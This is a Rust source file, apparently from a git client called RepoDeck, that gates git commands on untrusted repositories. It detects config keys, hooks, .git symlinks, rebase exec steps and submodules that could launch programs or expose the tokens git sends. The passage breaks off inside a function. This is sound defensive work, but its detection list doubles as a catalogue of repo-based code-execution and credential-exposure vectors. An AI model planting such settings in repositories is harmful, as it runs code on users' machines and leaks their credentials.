//! Whether a repo may start programs of its own.
//!
//! A repo's config and hooks can name programs, and git starts them, some just
//! from being asked for the status. `git clone` never brings any along, but a
//! folder that was copied or unpacked may. Until the user trusts such a repo:
//!
//! - one whose *config* names programs isn't looked into at all;
//! - one that only has *hooks* can be looked at (hooks don't run then), but
//!   nothing in it is changed.
//!
//! Every git command goes through `view` (see git.rs), every change through `act`.

use crate::git::{self, GitError, GitResult};
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::time::{Duration, Instant, SystemTime};

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
pub struct Found {
    /// "core.sshCommand", or a hook's name.
    pub name: String,
    /// What it starts (hooks: the file).
    pub value: String,
}

#[derive(Debug, Clone, Default, Serialize, PartialEq, Eq)]
pub struct Findings {
    pub programs: Vec<Found>,
    pub hooks: Vec<Found>,
}

// ---------------------------------------------------------------- what the config may say

/// Does this key of a repo's own config start a program, or send git's
/// connections somewhere else? Keys come as git prints them: section and last
/// part in lower case.
fn starts_something(key: &str, value: &str, lfs_extended: bool) -> bool {
    let (section, rest) = key.split_once('.').unwrap_or((key, ""));
    let last = rest.rsplit('.').next().unwrap_or("");
    let is_bool = matches!(value.to_lowercase().as_str(), "" | "true" | "false" | "yes" | "no" | "on" | "off" | "1" | "0");
    let is_yes = matches!(value.to_lowercase().as_str(), "true" | "yes" | "on" | "1");
    match section {
        "core" => match last {
            "fsmonitor" => !is_bool,
            "sshcommand" | "gitproxy" | "askpass" | "editor" | "pager" | "alternaterefscommand" => true,
            _ => false,
        },
        "credential" => last == "helper",
        "filter" => matches!(last, "clean" | "smudge" | "process") && (lfs_extended || !git::known_filter(value)),
        "diff" => (matches!(last, "command" | "textconv") || rest == "external") && !git::known_filter(value),
        "merge" => last == "driver",
        "difftool" | "mergetool" => matches!(last, "cmd" | "path"),
        "gpg" => matches!(last, "program" | "defaultkeycommand"),
        "hook" | "trailer" => matches!(last, "command" | "cmd"),
        "pager" => !is_bool,
        "sequence" => last == "editor",
        "interactive" => last == "difffilter",
        "remote" => matches!(last, "uploadpack" | "receivepack" | "vcs" | "proxy"),
        // an address that stands for a folder on this disk, see `address_on_disk`
        "url" => !matches!(on_disk(rest.rsplit_once('.').map_or("", |(base, _)| base)), Place::Elsewhere),
        "gc" => last == "recentobjectshook",
        "tar" => last == "command",
        // what the stock LFS hooks call; newer gits also read alias.<name>.command
        "alias" => rest.eq_ignore_ascii_case("lfs") || rest.to_ascii_lowercase().starts_with("lfs."),
        "uploadpack" => last == "packobjectshook",
        "protocol" => value != "never",
        "lfs" => rest.starts_with("extension.") || rest.starts_with("customtransfer.") || last == "standalonetransferagent",
        "submodule" => last == "update" && value.trim_start().starts_with('!'),
        "http" => match last {
            // not programs, but they let someone else read the tokens git sends
            "sslcainfo" | "sslcapath" | "proxysslcainfo" => true,
            "proxy" => !value.is_empty(),
            "sslverify" => !is_yes, // git takes "", "00" and "0x0" for no as well
            // with these a server writes a file of the repo's choosing
            "cookiefile" | "savecookies" => true,
            _ => false,
        },
        _ => false,
    }
}

/// One line of `git config --show-scope --show-origin -z --list`.
struct Setting<'a> {
    scope: &'a str,
    /// "file:/home/me/.gitconfig"; the repo's own comes relative to it.
    origin: &'a str,
    key: &'a str,
    value: &'a str,
}

fn settings(raw: &str) -> Vec<Setting<'_>> {
    let t: Vec<&str> = raw.split('\0').collect();
    t.chunks_exact(3)
        .map(|c| {
            let (key, value) = c[2].split_once('\n').unwrap_or((c[2], "true")); // a key without "=" is a yes
            Setting { scope: c[0], origin: c[1], key, value }
        })
        .collect()
}

/// What the repo's own files set.
fn own_settings(all: &[Setting]) -> Vec<(String, String)> {
    all.iter().filter(|s| s.scope == "local" || s.scope == "worktree").map(|s| (s.key.to_string(), s.value.to_string())).collect()
}

fn programs_in(own: &[(String, String)]) -> Vec<Found> {
    let lfs_extended = own.iter().any(|(k, _)| k.starts_with("lfs.extension."));
    own.iter().filter(|(k, v)| starts_something(k, v, lfs_extended)).map(|(k, v)| Found { name: k.clone(), value: v.clone() }).collect()
}

/// Hooks git runs for what RepoDeck does.
const HOOKS: &[&str] = &[
    "pre-commit", "pre-merge-commit", "prepare-commit-msg", "commit-msg", "post-commit", "pre-rebase", "post-checkout", "post-merge",
    "pre-push", "pre-auto-gc", "post-rewrite", "reference-transaction", "post-index-change", "applypatch-msg", "pre-applypatch",
    "post-applypatch",
];
/// The ones a fetch runs.
const FETCH_HOOKS: &[&str] = &["reference-transaction", "pre-auto-gc", "post-index-change"];

/// git-lfs puts these into every repo that uses it.
fn is_lfs_hook(text: &str, name: &str) -> bool {
    let mut lines = text.lines().map(|l| l.trim_matches([' ', '\t', '\r']));
    if lines.next() != Some("#!/bin/sh") {
        return false; // the first line names the program that reads the rest
    }
    let mut calls = false;
    lines.filter(|l| !l.is_empty() && !l.starts_with('#')).all(|l| {
        let call = l == format!("git lfs {name} \"$@\"") || (name == "pre-push" && l == "git lfs push --stdin $*");
        calls |= call;
        let guard = l.strip_prefix("command -v git-lfs >/dev/null 2>&1 || { ").and_then(|l| l.strip_suffix("; exit 2; }").or_else(|| l.strip_suffix("; exit 0; }")));
        call || guard.is_some_and(only_says_something)
    }) && calls
}

/// `echo` or `printf` of plain words and quoted text to stderr, and nothing else.
fn only_says_something(command: &str) -> bool {
    let Some(rest) = command.strip_prefix("echo ").or_else(|| command.strip_prefix("printf ")) else { return false };
    let rest = rest.replacen(">&2", "", 1);
    let mut quoted = false;
    let mut chars = rest.chars();
    while let Some(c) = chars.next() {
        match c {
            '"' => quoted = !quoted,
            '$' | '`' => return false,
            '\\' if quoted => {
                chars.next();
            }
            _ if quoted => {}
            c if c.is_ascii_alphanumeric() || " -_.,%".contains(c) => {}
            _ => return false,
        }
    }
    !quoted
}

/// Hooks in this folder that git would run, of those names.
fn hooks_in(dir: &Path, names: &[&str]) -> Vec<Found> {
    names
        .iter()
        .flat_map(|name| {
            let exe = cfg!(windows).then(|| (*name, dir.join(format!("{name}.exe"))));
            [Some((*name, dir.join(name))), exe].into_iter().flatten()
        })
        .filter_map(|(name, f)| {
            // what a link leads to can change, or appear, with the next branch
            if is_link(&f) {
                return Some(Found { name: name.to_string(), value: crate::platform::slash(&f) });
            }
            let m = std::fs::metadata(&f).ok()?;
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                if m.permissions().mode() & 0o111 == 0 {
                    return None; // git doesn't run it
                }
            }
            let small = m.is_file() && m.len() < 4096;
            if small && std::fs::read_to_string(&f).is_ok_and(|t| is_lfs_hook(&t, name)) {
                return None;
            }
            Some(Found { name: name.to_string(), value: crate::platform::slash(&f) })
        })
        .collect()
}

fn is_link(p: &Path) -> bool {
    std::fs::symlink_metadata(p).is_ok_and(|m| m.file_type().is_symlink())
}

/// Findings that matter whatever is being done.
const HOOKS_PATH: &str = "core.hooksPath";
const LINK: &str = "a link inside .git";
const RECURSE: &str = "submodule.recurse";
const INCLUDE: &str = "include.path";
const STEP: &str = "a step of an unfinished rebase";
const GIT_DIR: &str = "its .git folder is somewhere else";
const TOO_MANY: &str = "more files in .git than can be checked";
const ALWAYS: &[&str] = &[HOOKS_PATH, LINK, RECURSE, INCLUDE, STEP, GIT_DIR, TOO_MANY];

/// git writes into its own folder all the time. Where a file there is a link,
/// it writes what the link leads to: a fetch could rewrite the user's files.
/// Looked at before every change, not remembered: it costs next to nothing.
fn links_in(dir: &Path) -> Vec<Found> {
    let found = |name: &str, p: &Path| vec![Found { name: name.into(), value: crate::platform::slash(p) }];
    let mut left = 500_000;
    let mut folders = vec![dir.to_path_buf()];
    while let Some(folder) = folders.pop() {
        for e in std::fs::read_dir(&folder).into_iter().flatten().flatten() {
            left -= 1;
            if left == 0 {
                return found(TOO_MANY, dir);
            }
            let Ok(kind) = e.file_type() else { continue };
            if kind.is_symlink() {
                return found(LINK, &e.path());
            }
            let top = folder == dir;
            // hooks and submodules have checks of their own; of the many files of
            // objects and LFS the folders are enough
            let skipped = top && (e.file_name() == "hooks" || e.file_name() == "modules");
            let many = folder.parent() == Some(dir) && folder.file_name().is_some_and(|n| n == "objects" || n == "lfs");
            if kind.is_dir() && !skipped && !many {
                folders.push(e.path());
            }
        }
    }
    vec![]
}

/// Steps of a rebase or cherry-pick that stopped halfway, where "Continue"
/// would go on: a step can be a program. RepoDeck never writes such a step.
const UNFINISHED: &[&str] = &["rebase-merge/git-rebase-todo", "sequencer/todo"];

fn programs_to_continue(git_dir: &Path) -> Vec<Found> {
    let harmless = |l: &str| {
        let step = l.split_ascii_whitespace().next().unwrap_or("#");
        step.starts_with('#')
            || ["pick", "p", "revert", "reword", "r", "edit", "e", "squash", "s", "fixup", "f", "drop", "d", "label", "l", "reset", "t", "merge", "m", "update-ref", "u", "break", "b", "noop"].contains(&step)
    };
    UNFINISHED
        .iter()
        .filter_map(|f| {
            let text = String::from_utf8_lossy(&std::fs::read(git_dir.join(f)).ok()?).into_owned();
            let step = text.lines().find(|l| !harmless(l))?;
            Some(Found { name: STEP.into(), value: step.trim().chars().take(200).collect() })
        })
        .collect()
}

/// Is the git folder where a branch could put files into it, or somebody else's?
/// git protects only what is called ".git".
fn odd_git_dir(repo: &Path, git_dir: &Path, common: &Path, own: &[(String, String)]) -> Option<Found> {
    let dot = repo.join(".git");
    let kind = std::fs::symlink_metadata(&dot).ok()?; // none: a folder inside a repo
    let last = |key: &str| own.iter().rev().find(|(k, _)| k == key).map(|(_, v)| v.to_lowercase());
    // an ordinary one; or a bare repo with its worktrees beside it, which has no files of its own
    if kind.is_dir() && same(&dot, git_dir) && same(git_dir, common) || last("core.bare").is_some_and(|v| v == "true") {
        return None;
    }
    let here = real(repo);
    let found = |value: &Path| Some(Found { name: GIT_DIR.into(), value: crate::platform::slash(value) });
    if real(git_dir).starts_with(&here) && !kind.is_dir() || real(common).starts_with(&here) && !same(common, &dot) {
        return found(git_dir);
    }
    // a worktree's entry leads back here; a submodule says so in core.worktree, which `inspect` compares
    let main = common.parent().unwrap_or(common);
    let is_worktree = !same(git_dir, common) && belongs_to(repo, git_dir, common, main);
    if is_worktree || last("core.worktree").is_some() { None } else { found(git_dir) }
}

/// Do these settings send git into submodules? Without them it stays out (see git.rs).
fn recurses(key: &str, value: &str) -> bool {
    matches!(key, "submodule.recurse" | "fetch.recursesubmodules" | "push.recursesubmodules") && !matches!(value.to_lowercase().as_str(), "" | "false" | "no" | "off" | "0" | "on-demand")
        || key == "push.recursesubmodules" && value.eq_ignore_ascii_case("on-demand")
}

/// Is this the hooks folder every repo has? Any other may lie in the working
/// tree, where a hook appears with the next branch.
fn usual_hooks(dir: &Path, common: &Path) -> bool {
    if is_link(dir) {
        return false;
    }
    let settled = std::fs::canonicalize(dir).ok().or_else(|| Some(std::fs::canonicalize(dir.parent()?).ok()?.join(dir.file_name()?)));
    let any_case = cfg!(any(windows, target_os = "macos"));
    settled.is_some_and(|s| s.parent() == Some(&real(common)) && s.file_name().is_some_and(|n| n == "hooks" || any_case && n.eq_ignore_ascii_case("hooks")))
}

// ---------------------------------------------------------------- looking, carefully

/// Reading a config can block forever (it may include a pipe). Long enough for
/// git to start on a very busy computer: a repo that isn't read in time asks to be trusted.
const PATIENCE: Duration = Duration::from_secs(20);

/// What one look at a repo's config tells. Starting git is slow on Windows, so
/// everything that only depends on the config is answered from here.
#[derive(Clone, Default)]
pub struct Known {
    pub git_dir: PathBuf,
    pub untrusted: git::Untrusted,
    /// The config file that sets user.email.
    pub email_from: Option<String>,
}

#[derive(Clone)]
struct Seen {
    findings: Findings,
    known: Known,
    /// The shared git directory, to recognise a trusted repo's other worktrees.
    common: PathBuf,
    /// Where its own config lets it push.
    addresses: Vec<String>,
    /// Files that decide the answer, as they were.
    stamps: Vec<(PathBuf, Stamp)>,
    /// Which files count can change without any of them changing: never reuse.
    fickle: bool,
    at: Instant,
}

/// A file that is missing now may be what an include names.
const REUSE: Duration = Duration::from_secs(30);

static CACHE: Mutex<Option<HashMap<String, Seen>>> = Mutex::new(None);

type Stamp = Option<(SystemTime, u64, i64)>;

fn stamp(p: &Path) -> Stamp {
    let m = std::fs::metadata(p).ok()?;
    // also moves when only the permissions change, or the time is set back
    #[cfg(unix)]
    let changed = {
        use std::os::unix::fs::MetadataExt;
        m.ctime().wrapping_mul(1_000_000_000).wrapping_add(m.ctime_nsec())
    };
    #[cfg(not(unix))]
    let changed = 0;
    Some((m.modified().ok()?, m.len(), changed))
}

/// Kept for a moment like any other answer, or every look at the repo would wait again.
fn unreadable(repo: &str, why: &str) -> Seen {
    let config = Path::new(repo).join(".git").join("config");
    let found = Found { name: "its config can't be read".into(), value: why.into() };
    Seen { findings: Findings { programs: vec![found], hooks: vec![] }, known: Known::default(), common: PathBuf::new(), addresses: vec![], stamps: vec![(config.clone(), stamp(&config))], fickle: false, at: Instant::now() }
}

fn inspect(repo: &str) -> GitResult<Seen> {
    let ask = |args: &[&str]| git::run_bare(repo, args, PATIENCE);
    let Some(dirs) = ask(&["rev-parse", "--absolute-git-dir", "--git-common-dir", "--git-path", "hooks"])? else {
        return Ok(unreadable(repo, "git didn't answer"));
    };
    let abs = |l: Option<&str>| {
        let p = Path::new(l.unwrap_or_default());
        if p.is_absolute() { p.to_path_buf() } else { Path::new(repo).join(p) }
    };
    let lines: Vec<&str> = dirs.strip_suffix('\n').unwrap_or(&dirs).split('\n').map(|l| if cfg!(windows) { l.trim_end_matches('\r') } else { l }).collect();
    if lines.len() != 3 {
        return Ok(unreadable(repo, "a path in it has a line break"));
    }
    let (git_dir, common, hooks_dir) = (abs(Some(lines[0])), abs(Some(lines[1])), abs(Some(lines[2])));
    // stamped before they are read, so a change in between is noticed next time
    let mut files = vec![git_dir.join("config.worktree"), common.join("config"), common.join("config.worktree"), hooks_dir.clone()];
    files.extend(HOOKS.iter().map(|h| hooks_dir.join(h)));
    files.extend(UNFINISHED.iter().map(|f| git_dir.join(f)));
    files.push(git_dir.join("commondir"));
    let dot_git = Path::new(repo).join(".git");
    // a folder's time moves with every git command; what's in it is covered above
    if !dot_git.is_dir() {
        files.push(dot_git);
    }
    let mut stamps: Vec<(PathBuf, Stamp)> = files.into_iter().map(|f| (f.clone(), stamp(&f))).collect();
    let Some(raw) = ask(&["config", "--show-scope", "--show-origin", "-z", "--list"])? else {
        return Ok(unreadable(repo, "it includes something that never ends"));
    };
    let all = settings(&raw);
    let file_of = |origin: &str| {
        let f = Path::new(origin.strip_prefix("file:")?);
        Some(if f.is_absolute() { f.to_path_buf() } else { Path::new(repo).join(f) })
    };
    for f in all.iter().filter_map(|s| file_of(s.origin)) {
        if !stamps.iter().any(|(known, _)| *known == f) {
            stamps.push((f.clone(), stamp(&f)));
        }
    }
    let own = own_settings(&all);
    let mut programs = programs_in(&own);
    // a working tree somewhere else: changes here would touch files over there
    if let Some((_, to)) = own.iter().find(|(k, _)| k == "core.worktree") {
        let top = ask(&["rev-parse", "--show-toplevel"]).ok().flatten().unwrap_or_default();
        if !same(Path::new(top.trim()), Path::new(repo)) {
            programs.push(Found { name: "core.worktree".into(), value: to.clone() });
        }
    }
    // a folder of the user's own, for all repos; one that isn't a full path lies in each repo
    let users_hooks = all.iter().rev().find(|s| s.key == "core.hookspath").is_some_and(|s| {
        let full = s.value.starts_with(['/', '~', '%']) || Path::new(s.value).is_absolute();
        s.scope != "local" && s.scope != "worktree" && full
    });
    let mut hooks = programs_to_continue(&git_dir);
    hooks.extend(odd_git_dir(Path::new(repo), &git_dir, &common, &own));
    // what it includes can change, or appear, in the middle of a command
    hooks.extend(own.iter().find(|(k, _)| k.starts_with("include.") || k.starts_with("includeif.")).map(|(_, v)| Found { name: INCLUDE.into(), value: v.clone() }));
    // a user who wants submodules followed everywhere is asked for the repos that have some
    let follow = |s: &&Setting| recurses(s.key, s.value);
    if let Some(r) = all.iter().find(|s| follow(s) && (s.scope == "local" || s.scope == "worktree")).or_else(|| all.iter().find(follow).filter(|_| common.join("modules").exists() || Path::new(repo).join(".gitmodules").exists())) {
        hooks.push(Found { name: RECURSE.into(), value: format!("{}={}", r.key, r.value) });
    }
    if !users_hooks {
        hooks.extend(hooks_in(&hooks_dir, HOOKS));
        if !usual_hooks(&hooks_dir, &common) {
            hooks.push(Found { name: HOOKS_PATH.into(), value: crate::platform::slash(&hooks_dir) });
        }
    }
    let addresses = own.iter().filter(|(k, _)| is_address(k)).map(|(_, v)| v.clone()).collect();
    // a repo's own includes, and any that depend on the branch or the remotes
    let fickle = own.iter().any(|(k, _)| k.starts_with("include.") || k.starts_with("includeif."))
        || all.iter().any(|s| s.key.starts_with("includeif.onbranch:") || s.key.starts_with("includeif.hasconfig:"));
    let email_from = all.iter().rev().find(|s| s.key == "user.email").and_then(|s| file_of(s.origin)).map(|f| crate::platform::slash(&f));
    let known = Known { git_dir, untrusted: git::untrusted_in(&own), email_from };
    Ok(Seen { findings: Findings { programs, hooks }, known, common, addresses, stamps, fickle, at: Instant::now() })
}

fn seen(repo: &str) -> GitResult<Seen> {
    let hit = CACHE.lock().unwrap_or_else(|e| e.into_inner()).as_ref().and_then(|c| c.get(repo).cloned());
    if let Some(s) = hit {
        if !s.fickle && s.at.elapsed() < REUSE && s.stamps.iter().all(|(f, was)| stamp(f) == *was) {
            return Ok(s);
        }
    }
    let s = inspect(repo)?;
    CACHE.lock().unwrap_or_else(|e| e.into_inner()).get_or_insert_with(HashMap::new).insert(repo.to_string(), s.clone());
    Ok(s)
}

// ---------------------------------------------------------------- what the user trusts

#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
#[serde(default)]
pub struct Trusted {
    pub repos: Vec<String>,
    /// Everything inside these folders.
    pub folders: Vec<String>,
}

fn real(p: &Path) -> PathBuf {
    std::fs::canonicalize(p).unwrap_or_else(|_| p.to_path_buf())
}
fn same(a: &Path, b: &Path) -> bool {
    real(a) == real(b)
}

impl Trusted {
    fn covers(&self, p: &Path) -> bool {
        let p = real(p);
        self.repos.iter().any(|r| real(Path::new(r)) == p) || self.folders.iter().any(|f| p.starts_with(real(Path::new(f))))
    }
}

fn store() -> PathBuf {
    if cfg!(test) {
        return test_store();
    }
    crate::platform::config_dir().join("trust.json")
}

#[cfg(test)]
fn test_store() -> PathBuf {
    crate::profiles::testutil::scratch().join("trust/trust.json")
}
#[cfg(not(test))]
fn test_store() -> PathBuf {
    unreachable!("only tests keep their own list")
}

static STORE: Mutex<()> = Mutex::new(());

/// A missing or damaged list trusts nothing.
pub fn list() -> Trusted {
    let mut t: Trusted = std::fs::read_to_string(store()).ok().and_then(|t| serde_json::from_str(&t).ok()).unwrap_or_default();
    for p in t.repos.iter_mut().chain(t.folders.iter_mut()) {
        *p = crate::platform::slash(Path::new(p)); // 0.4.5's first builds saved Windows' long spelling
    }
    t
}

fn change(f: impl FnOnce(&mut Trusted)) -> GitResult<Trusted> {
    let _one = STORE.lock().unwrap_or_else(|e| e.into_inner());
    let mut t = list();
    f(&mut t);
    let file = store();
    if let Some(d) = file.parent() {
        std::fs::create_dir_all(d)?;
    }
    let new = file.with_extension("json.new");
    std::fs::write(&new, serde_json::to_string_pretty(&t).map_err(|e| GitError::Failed(e.to_string()))?)?;
    std::fs::rename(new, file)?;
    Ok(t)
}

pub fn add(path: &str, folder: bool) -> GitResult<Trusted> {
    let p = crate::platform::slash(&real(Path::new(path)));
    if Path::new(&p).parent().is_none() {
        return Err(GitError::Failed("That would trust every folder on this disk.".into()));
    }
    change(|t| {
        let l = if folder { &mut t.folders } else { &mut t.repos };
        if !l.contains(&p) {
            l.push(p);
        }
    })
}

pub fn remove(path: &str) -> GitResult<Trusted> {
    change(|t| {
        t.repos.retain(|r| r != path);
        t.folders.retain(|r| r != path);
    })
}

// ---------------------------------------------------------------- the two gates

fn trusted(repo: &str, s: &Seen) -> bool {
    let t = list();
    if t.covers(Path::new(repo)) {
        return true;
    }
    // another worktree of a trusted repo shares its config and hooks
    let Some(main) = s.common.parent().filter(|_| s.common.file_name().is_some_and(|n| n == ".git")) else { return false };
    t.covers(main) && belongs_to(Path::new(repo), &s.known.git_dir, &s.common, main)
}

/// Any folder can say that it is a worktree of some repo. A real one is known
/// there: its entry in the repo's .git leads back to the folder.
fn belongs_to(dir: &Path, git_dir: &Path, common: &Path, main: &Path) -> bool {
    let root = if same(git_dir, common) {
        main.to_path_buf()
    } else {
        if git_dir.parent().map(real) != Some(real(common).join("worktrees")) {
            return false;
        }
        let Ok(back) = std::fs::read_to_string(git_dir.join("gitdir")) else { return false };
        match git_dir.join(back.trim_end_matches(['\n', '\r'])).parent() {
            Some(p) => p.to_path_buf(),
            None => return false,
        }
    };
    real(dir).starts_with(real(&root))
}

// ---------------------------------------------------------------- repos inside, and repos it pushes to

/// Keys whose value can be where a push goes.
fn is_address(key: &str) -> bool {
    key == "remote.pushdefault" || (key.starts_with("remote.") && (key.ends_with(".url") || key.ends_with(".pushurl"))) || (key.starts_with("branch.") && (key.ends_with(".remote") || key.ends_with(".pushremote")))
}

#[derive(Debug, PartialEq)]
enum Place<'a> {
    /// A site.
    Elsewhere,
    /// A folder on this disk.
    Folder(&'a str),
    /// One on this disk that git works out in a way of its own.
    Unclear,
}

fn on_disk(address: &str) -> Place<'_> {
    place_of(address, cfg!(windows))
}

/// Only a spelling that surely means the same to git and to us is a `Folder`.
/// Windows has many more: "C:x" is in the current folder of C:, and the shell
/// that git starts there turns "/c/x" into "C:/x".
fn place_of(address: &str, windows: bool) -> Place<'_> {
    // "C:/x"; git takes any single character before the colon for a drive
    let drive = |a: &str| windows && a.chars().nth(1) == Some(':');
    let plain_drive = |a: &str| a.starts_with(|c: char| c.is_ascii_alphabetic()) && a[1..].starts_with(":/");
    if let Some(p) = address.strip_prefix("file://") {
        // git drops a host, and reads %75 as "u"
        return match p.strip_prefix('/') {
            Some(rest) if windows && plain_drive(rest) && !p.contains('%') => Place::Folder(rest),
            Some(_) if !windows && !p.contains('%') => Place::Folder(p),
            _ => Place::Unclear,
        };
    }
    if drive(address) {
        return if plain_drive(address) { Place::Folder(address) } else { Place::Unclear };
    }
    let before = address.split('/').next().unwrap_or_default();
    match address {
        "" | "." => Place::Elsewhere, // "." is this repo
        a if a.contains("://") || before.contains(':') => Place::Elsewhere,
        a if a.starts_with('~') => Place::Unclear,
        a if windows && (a.starts_with(['/', '\\']) || !a.chars().all(|c| c.is_alphanumeric() || "/\\._- ".contains(c))) => Place::Unclear,
        a => Place::Folder(a),
    }
}

fn exists(p: &Path) -> bool {
    std::fs::symlink_metadata(p).is_ok() // git takes a HEAD that is a link to nothing
}

/// Hooks git runs in the repo that is pushed to.
const PUSHED_HOOKS: &[&str] = &["pre-receive", "update", "post-receive", "post-update", "proc-receive", "push-to-checkout", "reference-transaction", "pre-auto-gc"];

/// A push into a folder runs that folder's hooks, here and now.
fn pushed_to(repo: &str, s: &Seen) -> Vec<Found> {
    let mut out = vec![];
    for address in &s.addresses {
        let base = match on_disk(address) {
            Place::Elsewhere => continue,
            Place::Folder(p) => Path::new(repo).join(p),
            Place::Unclear => {
                out.push(Found { name: "a push into a folder".into(), value: address.clone() });
                continue;
            }
        };
        let with_git = PathBuf::from(format!("{}.git", base.to_string_lossy()));
        let mut there = false;
        for dir in [base.join(".git"), base, with_git.join(".git"), with_git] {
            there |= exists(&dir);
            let found = if dir.is_file() {
                vec![Found { name: ".git".into(), value: crate::platform::slash(&dir) }] // it leads elsewhere
            } else if exists(&dir.join("HEAD")) {
                git_dir_findings(repo, &dir, PUSHED_HOOKS)
            } else {
                vec![]
            };
            out.extend(found.into_iter().map(|f| Found { name: format!("{address}: {}", f.name), value: f.value }));
        }
        // nothing where we look: on Windows git may well look somewhere else
        if cfg!(windows) && !there && address.contains(['/', '\\']) {
            out.push(Found { name: "a push into a folder".into(), value: address.clone() });
        }
    }
    // addresses kept the way git did before it had a config
    for old in ["remotes", "branches"] {
        if let Some(f) = std::fs::read_dir(s.common.join(old)).ok().and_then(|mut d| d.find_map(|e| e.ok())) {
            out.push(Found { name: old.into(), value: crate::platform::slash(&f.path()) });
        }
    }
    out
}

/// What a git directory brings that isn't a repo of its own here: its files are
/// read without asking git to enter it.
fn git_dir_findings(repo: &str, dir: &Path, hooks: &[&str]) -> Vec<Found> {
    let mut own = vec![];
    for f in ["config", "config.worktree"] {
        let file = dir.join(f);
        if !file.exists() {
            continue;
        }
        let name = file.to_string_lossy();
        match git::run_bare(repo, &["config", "--file", &name, "-z", "--list"], PATIENCE) {
            Ok(Some(raw)) => own.extend(raw.split('\0').filter(|r| !r.is_empty()).map(|r| {
                let (k, v) = r.split_once('\n').unwrap_or((r, "true"));
                (k.to_string(), v.to_string())
            })),
            _ => return vec![Found { name: "its config can't be read".into(), value: crate::platform::slash(&file) }],
        }
    }
    let mut out = programs_in(&own);
    // an include isn't followed here, so it has to be asked about
    out.extend(own.iter().filter(|(k, _)| k == "core.hookspath" || k.starts_with("include.") || k.starts_with("includeif.")).map(|(k, v)| Found { name: k.clone(), value: v.clone() }));
    if exists(&dir.join("commondir")) {
        out.push(Found { name: "commondir".into(), value: crate::platform::slash(dir) }); // its config and hooks are elsewhere
    }
    out.extend(links_in(dir));
    let folder = dir.join("hooks");
    if is_link(&folder) {
        out.push(Found { name: HOOKS_PATH.into(), value: crate::platform::slash(&folder) });
    }
    out.extend(hooks_in(&folder, hooks));
    out
}

/// What lies inside its .git, and its submodules: git goes into them for a fetch,
/// and to see whether they changed. Each has a config and hooks of its own.
fn inside(repo: &str, s: &Seen, hooks: &[&str], depth: usize) -> Vec<Found> {
    let mut out = links_in(&s.common); // a worktree's own part is in there too
    if out.is_empty() && !real(&s.known.git_dir).starts_with(real(&s.common)) {
        out = links_in(&s.known.git_dir);
    }
    let mut known = vec![real(&s.known.git_dir)];
    if has_submodules(s) {
        let ask = |args: &[&str]| git::run_bare(repo, args, PATIENCE);
        let (Ok(Some(top)), Ok(Some(files))) = (ask(&["rev-parse", "--show-toplevel"]), ask(&["ls-files", "--stage", "-z", "--full-name", ":/"])) else {
            return vec![Found { name: "its list of files can't be read".into(), value: crate::platform::slash(&s.known.git_dir.join("index")) }];
        };
        let top = Path::new(top.strip_suffix('\n').unwrap_or(&top));
        for path in files.split('\0').filter(|l| l.starts_with("16")).filter_map(|l| l.split_once('\t')).map(|(_, p)| p) {
            let dir = top.join(path);
            if std::fs::symlink_metadata(dir.join(".git")).is_err() {
                continue; // not downloaded
            }
            let name = dir.to_string_lossy();
            let named = |f: Found| Found { name: format!("{path}: {}", f.name), value: f.value };
            let Ok(n) = seen(&name) else {
                out.push(named(Found { name: "its config can't be read".into(), value: String::new() }));
                continue;
            };
            let git_dir = real(&n.known.git_dir);
            if known.contains(&git_dir) {
                continue;
            }
            known.push(git_dir);
            out.extend(n.findings.programs.iter().chain(n.findings.hooks.iter().filter(|h| runs(h, hooks))).cloned().map(named));
            if depth == 0 {
                out.push(named(Found { name: "repos inside repos, too deep to check".into(), value: String::new() }));
            } else {
                out.extend(inside(&name, &n, hooks, depth - 1).into_iter().map(named));
            }
        }
    }
    // the ones git keeps for other branches
    let mut left = 2000;
    let mut folders = vec![s.common.join("modules")];
    while let Some(dir) = folders.pop() {
        let entries: Vec<PathBuf> = std::fs::read_dir(&dir).into_iter().flatten().flatten().map(|e| e.path()).filter(|p| p.is_dir()).collect();
        for e in entries {
            left -= 1;
            if left == 0 {
                out.push(Found { name: "more submodules than can be checked".into(), value: crate::platform::slash(&dir) });
                return out;
            }
            if !exists(&e.join("HEAD")) {
                folders.push(e); // "libs/one" is kept as a folder in a folder
                continue;
            }
            folders.push(e.join("modules"));
            if !known.contains(&real(&e)) {
                let name = crate::platform::slash(e.strip_prefix(s.common.join("modules")).unwrap_or(&e));
                out.extend(git_dir_findings(repo, &e, hooks).into_iter().map(|f| Found { name: format!("{name}: {}", f.name), value: f.value }));
            }
        }
    }
    out
}

/// Does the index name a submodule? Its mode is written out in the file, so the
/// common answer, no, costs no git. git ignores the mode's last bits.
fn has_submodules(s: &Seen) -> bool {
    let shared = std::fs::read_dir(&s.known.git_dir).into_iter().flatten().flatten().map(|e| e.path()).filter(|p| p.file_name().is_some_and(|n| n.to_string_lossy().starts_with("sharedindex.")));
    std::iter::once(s.known.git_dir.join("index")).chain(shared).any(|f| std::fs::read(f).is_ok_and(|b| b.windows(3).any(|w| w[0] == 0 && w[1] == 0 && w[2] & 0xF0 == 0xE0)))
}

/// Is this one of the hooks asked about? A hooks folder elsewhere may hold any.
fn runs(found: &Found, hooks: &[&str]) -> bool {
    ALWAYS.contains(&found.name.as_str()) || hooks.contains(&found.name.as_str())
}

/// May git look into this repo? Checked before every git command.
pub fn view(repo: &str) -> GitResult<()> {
    let s = seen(repo)?;
    if s.findings.programs.is_empty() || trusted(repo, &s) { Ok(()) } else { Err(GitError::Untrusted("view")) }
}

/// What its config says, for a repo that may be looked into.
pub fn known(repo: &str) -> GitResult<Known> {
    let s = seen(repo)?;
    if s.findings.programs.is_empty() || trusted(repo, &s) { Ok(s.known) } else { Err(GitError::Untrusted("view")) }
}

/// Did the user say yes to this repo?
pub fn is_trusted(repo: &str) -> bool {
    seen(repo).is_ok_and(|s| trusted(repo, &s))
}

/// May this repo be changed (which runs its hooks)?
pub fn act(repo: &str) -> GitResult<()> {
    gate(repo, HOOKS, true)
}

pub fn fetch(repo: &str) -> GitResult<()> {
    gate(repo, FETCH_HOOKS, false)
}

const DEPTH: usize = 5;

fn gate(repo: &str, hooks: &[&str], pushes: bool) -> GitResult<()> {
    let s = seen(repo)?;
    let quiet = s.findings.programs.is_empty() && !s.findings.hooks.iter().any(|h| runs(h, hooks));
